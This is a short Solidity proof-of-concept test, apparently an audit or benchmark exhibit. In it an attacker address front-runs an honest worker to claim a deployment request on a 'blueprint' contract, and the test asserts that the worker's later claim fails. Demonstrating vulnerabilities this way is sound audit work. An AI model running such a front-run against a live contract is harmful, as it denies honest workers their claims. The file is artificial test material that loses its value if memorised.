// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L01_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);
    address internal constant USER = address(0xCAFE);

    function _createRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");
        bytes32 req1 = _createRequest(pid1);
        bytes32 req2 = _createRequest(pid2);

        // Before attack: an honest worker can claim a fresh deployment request.
        vm.prank(workerAddress);
        bool okBefore = _probe(
            "claimDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "honest worker could not claim before attack");

        // Attacker front-runs the honest worker and claims the second request first.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // After attack: the honest worker's fresh claim on the same request reverts.
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "claimDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "honest worker claim unexpectedly succeeded after front-run");
    }
}
